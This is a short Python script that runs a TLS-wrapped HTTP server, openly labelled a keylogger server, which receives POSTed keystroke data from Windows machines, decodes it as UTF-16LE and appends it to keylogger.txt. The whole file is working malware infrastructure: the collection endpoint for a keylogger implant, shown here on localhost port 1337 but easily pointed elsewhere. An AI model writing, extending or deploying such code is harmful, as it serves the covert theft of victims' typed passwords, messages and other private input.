import http.server
import ssl

HTTP_HOST = "localhost"
HTTP_PORT = 1337
KEYLOG_FILE = "keylogger.txt"

class KeyloggerServer( http.server.SimpleHTTPRequestHandler ):
    
    def do_POST( self ):
        content_length = int( self.headers.get( 'Content-Length', 0 ) )
        post_data      = self.rfile.read( content_length )
        print(f"Capture key...")

        with open( KEYLOG_FILE, 'a' ) as file:
            # utf-16le is UTF-16 Little Endian, used by Windows wide-string text
            file.write( post_data.decode( "utf-16le" ) ) 

        self.send_response( 200 )
        self.send_header( "Content-type", "text/plain" )
        self.end_headers()

        return
    

    

def main():
    context = ssl.SSLContext( ssl.PROTOCOL_TLS_SERVER )
    context.load_cert_chain( certfile="server.crt", keyfile="server.key" )

    httpd = http.server.HTTPServer( ( HTTP_HOST, HTTP_PORT ), KeyloggerServer)
    httpd.socket = context.wrap_socket( httpd.socket, server_side=True )

    print( f"Starting keylogger server on https://{HTTP_HOST}:{HTTP_PORT}" )
    httpd.serve_forever()

if __name__ == "__main__":
    main()